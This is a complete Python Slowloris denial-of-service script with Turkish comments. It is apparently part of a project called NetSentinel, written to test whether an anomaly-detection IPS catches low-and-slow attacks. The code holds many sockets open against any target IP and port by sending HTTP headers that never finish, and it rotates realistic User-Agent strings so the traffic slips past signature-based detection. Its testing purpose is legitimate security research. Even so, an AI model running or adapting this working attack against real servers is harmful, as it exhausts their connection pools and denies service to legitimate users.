#!/usr/bin/env python3
"""
NetSentinel — Slowloris Attack Simulation
=============================================
Low-and-Slow DoS saldırısı: Hedef sunucuya çok sayıda HTTP bağlantısı açar
ve tamamlanmamış header'lar göndererek bağlantıları saatlerce açık tutar.

Sunucu bağlantı havuzu tükenir, yeni kullanıcılar bağlanamaz.
Trafik hacmi düşüktür — imza tabanlı IDS (Snort) bunu kaçırır.
N-IPS'in Isolation Forest modeli "duration" anomalisinden yakalar.

Usage (Kali Linux'tan):
    python3 attack_slowloris.py <TARGET_IP>
    python3 attack_slowloris.py <TARGET_IP> --port 8080 --sockets 200
"""

import argparse
import logging
import random
import socket
import sys
import time

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)-8s | %(message)s",
    datefmt="%H:%M:%S",
)
logger = logging.getLogger("slowloris")

# Rastgele User-Agent'lar (gerçekçi görünmesi için)
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) Mobile/15E148",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
]


def create_socket(target: str, port: int) -> socket.socket | None:
    """Hedef sunucuya yeni bir TCP bağlantısı aç."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((target, port))

        # Tamamlanmamış HTTP GET isteği gönder (bağlantıyı açık tutmak için)
        ua = random.choice(USER_AGENTS)
        s.send(f"GET /?{random.randint(0, 9999)} HTTP/1.1\r\n".encode())
        s.send(f"User-Agent: {ua}\r\n".encode())
        s.send(f"Accept-Language: en-US,en;q=0.5\r\n".encode())
        # Header'ı kasıtlı olarak TAMAMLAMIYORUZ — \r\n\r\n göndermiyoruz

        return s
    except socket.error as e:
        logger.debug(f"Socket error: {e}")
        return None


def main():
    parser = argparse.ArgumentParser(
        description="Slowloris — Low-and-Slow DoS Attack Simulation"
    )
    parser.add_argument("target", help="Target IP address")
    parser.add_argument("--port", type=int, default=80, help="Target port (default: 80)")
    parser.add_argument("--sockets", type=int, default=200, help="Number of sockets (default: 200)")
    parser.add_argument("--interval", type=int, default=15, help="Keep-alive interval in seconds (default: 15)")
    parser.add_argument("--duration", type=int, default=120, help="Attack duration in seconds (default: 120)")
    args = parser.parse_args()

    print("=" * 60)
    print("  ⚡ Slowloris — Low-and-Slow DoS Simulation")
    print("=" * 60)
    print(f"  Target:     {args.target}:{args.port}")
    print(f"  Sockets:    {args.sockets}")
    print(f"  Interval:   {args.interval}s")
    print(f"  Duration:   {args.duration}s")
    print("=" * 60)
    print()

    # Soketleri oluştur
    sockets: list[socket.socket] = []
    logger.info(f"Creating {args.sockets} sockets...")

    for i in range(args.sockets):
        s = create_socket(args.target, args.port)
        if s:
            sockets.append(s)

    logger.info(f"✅ {len(sockets)} sockets connected")

    # Ana döngü — keep-alive header'ları gönder
    start_time = time.time()
    round_num = 0

    try:
        while time.time() - start_time < args.duration:
            round_num += 1
            elapsed = int(time.time() - start_time)

            logger.info(
                f"Round {round_num} | Elapsed: {elapsed}s | "
                f"Active sockets: {len(sockets)}"
            )

            # Her sokete tamamlanmamış bir header satırı daha gönder
            # Bu sunucunun "bağlantı hâlâ aktif" diye düşünmesini sağlar
            dead_sockets = []
            for s in sockets:
                try:
                    header = f"X-a: {random.randint(1, 5000)}\r\n"
                    s.send(header.encode())
                except socket.error:
                    dead_sockets.append(s)

            # Kopan soketleri temizle ve yenilerini aç
            for s in dead_sockets:
                sockets.remove(s)

            diff = args.sockets - len(sockets)
            if diff > 0:
                logger.info(f"  Reopening {diff} dropped sockets...")
                for _ in range(diff):
                    new_s = create_socket(args.target, args.port)
                    if new_s:
                        sockets.append(new_s)

            time.sleep(args.interval)

    except KeyboardInterrupt:
        logger.info("Attack stopped by user")

    # Temizlik
    elapsed = int(time.time() - start_time)
    for s in sockets:
        try:
            s.close()
        except socket.error:
            pass

    print()
    print("=" * 60)
    print(f"  Slowloris finished — {round_num} rounds, {elapsed}s total")
    print(f"  Peak sockets: {args.sockets}")
    print("=" * 60)


if __name__ == "__main__":
    main()
